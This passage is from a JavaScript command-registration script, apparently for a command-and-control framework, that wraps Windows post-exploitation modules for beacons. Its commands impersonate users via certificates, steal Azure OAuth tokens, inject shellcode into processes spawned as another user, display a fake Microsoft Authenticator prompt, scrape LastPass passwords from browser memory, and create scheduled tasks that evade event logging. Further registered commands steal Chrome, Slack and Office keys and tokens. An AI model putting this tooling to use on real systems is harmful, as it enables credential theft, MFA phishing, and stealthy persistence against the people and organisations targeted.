    let install = parseInt(parsed_json["install"]);
    let machine = parseInt(parsed_json["machine"]);
    let app_policy = parseInt(parsed_json["app_policy"]);
    let dns = parseInt(parsed_json["dns"]);

    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr,wstr,short,short,short,short", [ca, template, subject, altname, alturl, install, machine, app_policy, dns]);
    let bof_path = ax.script_dir() + "adcs_request/adcs_request." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: ADCS certificate request");
});

var cmd_make_token_cert = ax.create_command("make_token_cert", "Impersonates the alt name of a .pfx (imported to the user store, used, then removed)", "make_token_cert /path/to/cert.pfx");
cmd_make_token_cert.addArgString("pfx_path", true, "Local path of the .pfx file");
cmd_make_token_cert.addArgString("password", "Password of the .pfx", "");
cmd_make_token_cert.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pfx_path = parsed_json["pfx_path"];
    let password = parsed_json["password"];

    let cert_data = ax.file_read(pfx_path);
    if (cert_data.length === 0) {
        throw new Error("Failed to read PFX file: " + pfx_path);
    }

    let bof_params = ax.bof_pack("bytes,wstr", [cert_data, password]);
    let bof_path = ax.script_dir() + "make_token_cert/make_token_cert." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Make token from certificate");
});

var cmd_get_azure_token = ax.create_command("get_azure_token", "Runs an OAuth code grant against Azure with a saved browser login and prints the tokens", "get_azure_token CLIENT_ID SCOPE 0");
cmd_get_azure_token.addArgString("client_id", true, "Client ID with consent in the tenant that accepts http://localhost as a redirect URL (see ROADtools firstpartyscopes.json)");
cmd_get_azure_token.addArgString("scope", true, "Scope expected by the client ID (quote it if it has spaces)");
cmd_get_azure_token.addArgString("browser", true, "Browser: 0 = Edge, 1 = Chrome, 2 = default https handler, 3 = other (give browser_path)");
cmd_get_azure_token.addArgString("hint", "Email of the saved login to use (required when more than one exists)", "");
cmd_get_azure_token.addArgString("browser_path", "Full path of the browser executable, for a non-standard path or browser", "");
cmd_get_azure_token.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let client_id = parsed_json["client_id"];
    let scope = parsed_json["scope"];
    let browser = parseInt(parsed_json["browser"]);
    let hint = parsed_json["hint"];
    let browser_path = parsed_json["browser_path"];

    let bof_params = ax.bof_pack("cstr,cstr,int,cstr,cstr", [client_id, scope, browser, hint, browser_path]);
    let bof_path = ax.script_dir() + "get_azure_token/get_azure_token." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Get Azure token");
});

// ========================================
// Miscellaneous Commands
// ========================================

var cmd_get_priv = ax.create_command("get_priv", "Enables a privilege in the current token", "get_priv SeDebugPrivilege");
cmd_get_priv.addArgString("privilege", true, "Privilege name as shown by whoami /all, e.g. SeDebugPrivilege");
cmd_get_priv.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let privilege = parsed_json["privilege"];

    let bof_params = ax.bof_pack("cstr", [privilege]);
    let bof_path = ax.script_dir() + "get_priv/get_priv." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Activate privilege");
});

var cmd_shutdown = ax.create_command("shutdown", "Shuts down or reboots the local or a remote system (remote needs admin)", "shutdown \"\" \"Rebooting\" 0 1 1");
cmd_shutdown.addArgString("hostname", true, "Target host, or \"\" for the local system");
cmd_shutdown.addArgString("message", true, "Message shown to the user, in quotes (\"\" for none)");
cmd_shutdown.addArgString("time", true, "Seconds before the shutdown; 0 = immediately. Anything above 0 prompts the user");
cmd_shutdown.addArgString("closeapps", true, "0 = let the user save first, 1 = close applications with unsaved changes");
cmd_shutdown.addArgString("reboot", true, "1 = reboot, 0 = stay off");
cmd_shutdown.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let message = parsed_json["message"];
    let time = parseInt(parsed_json["time"]);
    let closeapps = parseInt(parsed_json["closeapps"]);
    let reboot = parseInt(parsed_json["reboot"]);

    if ((closeapps !== 0 && closeapps !== 1) || (reboot !== 0 && reboot !== 1)) {
        throw new Error("CLOSEAPPS and REBOOT must be 0 or 1");
    }

    let bof_params = ax.bof_pack("cstr,cstr,int,short,short", [hostname, message, time, closeapps, reboot]);
    let bof_path = ax.script_dir() + "shutdown/shutdown." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: System shutdown/reboot");
});

var cmd_shspawnas = ax.create_command("shspawnas", "Spawns a process as another user and injects shellcode (an interactive logon is recorded)", "shspawnas DOMAIN username password /path/to/shellcode.bin");
cmd_shspawnas.addArgString("domain", true, "Domain, or \"\" to log on to the local machine");
cmd_shspawnas.addArgString("username", true, "User name (must be allowed to log on interactively)");
cmd_shspawnas.addArgString("password", true, "Password");
cmd_shspawnas.addArgString("shellcode_path", true, "Local path of the shellcode file");
cmd_shspawnas.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let domain = parsed_json["domain"];
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let shellcode_path = parsed_json["shellcode_path"];

    let shellcode = ax.file_read(shellcode_path);
    if (shellcode.length === 0) {
        throw new Error("Failed to read shellcode file: " + shellcode_path);
    }

    let bof_params = ax.bof_pack("wstr,wstr,wstr,bytes", [domain, username, password, shellcode]);
    let bof_path = ax.script_dir() + "shspawnas/shspawnas." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Spawn as user");
});

// ========================================
// Register Command Group
// ========================================

// ========================================
// Added from upstream (TrustedSec, 2026)
// ========================================

var cmd_disableuser = ax.create_command("disableuser", "Disables a user account", "disableuser jdoe CORP");
cmd_disableuser.addArgString("username", true);
cmd_disableuser.addArgString("domain", "Domain, or empty for a local account", "");
cmd_disableuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    // BOF reads domain/host first, then user name (same as enableuser).
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["domain"] || "", parsed_json["username"]]);
    let bof_path = ax.script_dir() + "disableuser/disableuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Disable user account");
});

var cmd_ask_mfa = ax.create_command("ask_mfa", "Shows a fake Microsoft Authenticator approval prompt with a number (closes after 30 s)", "ask_mfa 42");
cmd_ask_mfa.addArgInt("number", true, "Number to display (0-99)");
cmd_ask_mfa.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let number = parsed_json["number"];
    if (!(number >= 0 && number <= 99)) {
        throw new Error("number must be between 0 and 99");
    }
    let bof_params = ax.bof_pack("int", [number]);
    let bof_path = ax.script_dir() + "ask_mfa/ask_mfa." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Ask MFA");
});

var cmd_stayawake = ax.create_command("stayawake", "Keep the system and/or display awake (SetThreadExecutionState)", "stayawake 1 0 1");
cmd_stayawake.addArgInt("awake", true, "Keep the system awake: 0 or 1");
cmd_stayawake.addArgInt("away", "Away mode: 0 or 1 (only with awake 1)", 0);
cmd_stayawake.addArgInt("display", "Keep the display awake: 0 or 1 (only with awake 1)", 0);
cmd_stayawake.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let awake = parsed_json["awake"], away = parsed_json["away"] || 0, display = parsed_json["display"] || 0;
    for (let v of [awake, away, display]) {
        if (v !== 0 && v !== 1) throw new Error("awake, away and display must each be 0 or 1");
    }
    if (awake === 0 && (away !== 0 || display !== 0)) {
        throw new Error("away and display cannot be set when awake is 0");
    }
    let bof_params = ax.bof_pack("short,short,short", [awake, away, display]);
    let bof_path = ax.script_dir() + "stayawake/stayawake." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stay awake");
});

var cmd_lastpass = ax.create_command("lastpass", "Searches LastPass browser processes' memory for passwords and hashes (parse the output with process_lp_files.py)", "lastpass 1234 5678");
cmd_lastpass.addArgString("pids", true, "One or more process IDs of the browser processes running LastPass, separated by spaces or commas");
cmd_lastpass.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pids = parsed_json["pids"].split(/[\s,]+/).filter(p => p.length > 0).map(p => Number(p));
    if (pids.length === 0 || pids.some(p => !Number.isInteger(p) || p <= 0 || p > 0xFFFFFFFF)) {
        throw new Error("pids must be one or more process IDs");
    }
    // Each PID as a 4-byte little-endian int, then a 0 terminator.
    let bytes = [];
    for (let pid of pids.concat([0]))
        bytes.push(pid & 0xFF, (pid >>> 8) & 0xFF, (pid >>> 16) & 0xFF, (pid >>> 24) & 0xFF);
    let bof_params = ax.bof_pack("int,bytes", [pids.length, bytes_base64(bytes)]);
    let bof_path = ax.script_dir() + "lastpass/lastpass." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Search LastPass memory");
});

var cmd_adcs_request_on_behalf = ax.create_command("adcs_request_on_behalf", "Requests a certificate on behalf of another user with an enrollment agent certificate; the new .pfx appears in Downloads", "adcs_request_on_behalf User EXAMPLE\\\\Administrator /tmp/enroll.pfx Admin.pfx");
cmd_adcs_request_on_behalf.addArgString("template", true, "Certificate template to request for the target user");
cmd_adcs_request_on_behalf.addArgString("requester", true, "DOMAIN\\\\user to request the certificate on behalf of");
cmd_adcs_request_on_behalf.addArgString("agent_pfx", true, "Local path of the enrollment agent .pfx (with the XCN_OID_ENROLLMENT_AGENT application policy)");
cmd_adcs_request_on_behalf.addArgString("download_name", true, "File name for the new .pfx in Downloads");
cmd_adcs_request_on_behalf.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let agent_pfx = parsed_json["agent_pfx"];
    let pfx_data = ax.file_read(agent_pfx);
    if (pfx_data.length === 0) {
        throw new Error("Failed to read enrollment agent PFX: " + agent_pfx);
    }
    let bof_params = ax.bof_pack("wstr,wstr,cstr,bytes", [parsed_json["template"], parsed_json["requester"], parsed_json["download_name"], pfx_data]);
    let bof_path = ax.script_dir() + "adcs_request_on_behalf/adcs_request_on_behalf." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: ADCS request on behalf");
});

var cmd_ghost_task = ax.create_command("ghost_task", "Creates or deletes a scheduled task through registry keys only, without events 4698 and 106 (needs SYSTEM; loaded when the Schedule service restarts)", "ghost_task localhost add MyTask C:\\\\Windows\\\\System32\\\\cmd.exe \"/c whoami\" SYSTEM daily 22:30");
cmd_ghost_task.addArgString("hostname", true, "Remote computer name, or localhost");
cmd_ghost_task.addArgString("operation", true, "add = create or modify the task, delete = delete it (both take effect when the Schedule service restarts)");
cmd_ghost_task.addArgString("taskname", true, "Name of the scheduled task");
cmd_ghost_task.addArgString("program", "add: program to run", "");
cmd_ghost_task.addArgString("argument", "add: arguments for the program (\"\" for none)", "");
cmd_ghost_task.addArgString("username", "add: account the task runs as", "");
cmd_ghost_task.addArgString("scheduletype", "add: trigger: second, daily, weekly or logon", "");
cmd_ghost_task.addArgString("time", "add: for second, the interval in seconds; for daily and weekly, the time of day (e.g. 22:30)", "");
cmd_ghost_task.addArgString("days", "add: for weekly, the days to run, comma separated (e.g. monday,thursday)", "");
cmd_ghost_task.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let operation = parsed_json["operation"].toLowerCase();
    let taskname = parsed_json["taskname"];
    let bof_params;

    // The BOF's first value is the .cna's argument count (arguments + 1).
    if (operation === "delete") {
        bof_params = ax.bof_pack("int,cstr,cstr,cstr", [4, hostname, operation, taskname]);
    } else if (operation === "add") {
        let program = parsed_json["program"] || "";
        let argument = parsed_json["argument"] || "";
        let username = parsed_json["username"] || "";
        let scheduletype = (parsed_json["scheduletype"] || "").toLowerCase();
        let time = parsed_json["time"] || "";
        let days = parsed_json["days"] || "";
        if (!program || !username || !scheduletype) {
            throw new Error("add needs program, argument (\"\" for none), username and scheduletype");
        }
        let base = [hostname, operation, taskname, program, argument, username, scheduletype];
        if (scheduletype === "logon") {
            bof_params = ax.bof_pack("int,cstr,cstr,cstr,cstr,cstr,cstr,cstr", [8].concat(base));
        } else if (scheduletype === "second" || scheduletype === "daily") {
            if (!time) throw new Error(scheduletype === "second" ? "second needs the interval in seconds" : "daily needs a time of day (e.g. 22:30)");
            bof_params = ax.bof_pack("int,cstr,cstr,cstr,cstr,cstr,cstr,cstr,cstr", [9].concat(base, [time]));
        } else if (scheduletype === "weekly") {
            if (!time || !days) throw new Error("weekly needs a time of day (e.g. 22:30) and days (e.g. monday,thursday)");
            bof_params = ax.bof_pack("int,cstr,cstr,cstr,cstr,cstr,cstr,cstr,cstr,cstr", [10].concat(base, [time, days.toLowerCase()]));
        } else {
            throw new Error("scheduletype must be second, daily, weekly or logon");
        }
    } else {
        throw new Error("operation must be add or delete");
    }
    let bof_path = ax.script_dir() + "ghost_task/ghost_task." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Ghost scheduled task");
});

var group_remote = ax.create_commands_group("Remote-BOF", [
    cmd_sc_description,
    cmd_sc_config,
    cmd_sc_failure,
    cmd_sc_create,
    cmd_sc_delete,
    cmd_sc_stop,
    cmd_sc_start,
    cmd_reg_set,
    cmd_reg_delete,
    cmd_reg_save,
    cmd_schtaskscreate,
    cmd_schtasksdelete,
    cmd_schtasksstop,
    cmd_schtasksrun,
    cmd_procdump,
    cmd_processlisthandles,
    cmd_processdestroy,
    cmd_suspend,
    cmd_resume,
    cmd_enableuser,
    cmd_setuserpass,
    cmd_addusertogroup,
    cmd_adduser,
    cmd_unexpireuser,
    cmd_chromekey,
    cmd_slackkey,
    cmd_office_tokens,
    cmd_slack_cookie,
    cmd_global_unprotect,
    cmd_adcs_request,
    cmd_make_token_cert,
    cmd_get_azure_token,
    cmd_get_priv,
    cmd_shutdown,
    cmd_shspawnas,
    cmd_disableuser,
    cmd_ask_mfa,
    cmd_stayawake,
    cmd_lastpass,
    cmd_adcs_request_on_behalf,
    cmd_ghost_task
]);
ax.register_commands_group(group_remote, ["beacon", "gopher", "kharon"], ["windows"], []);
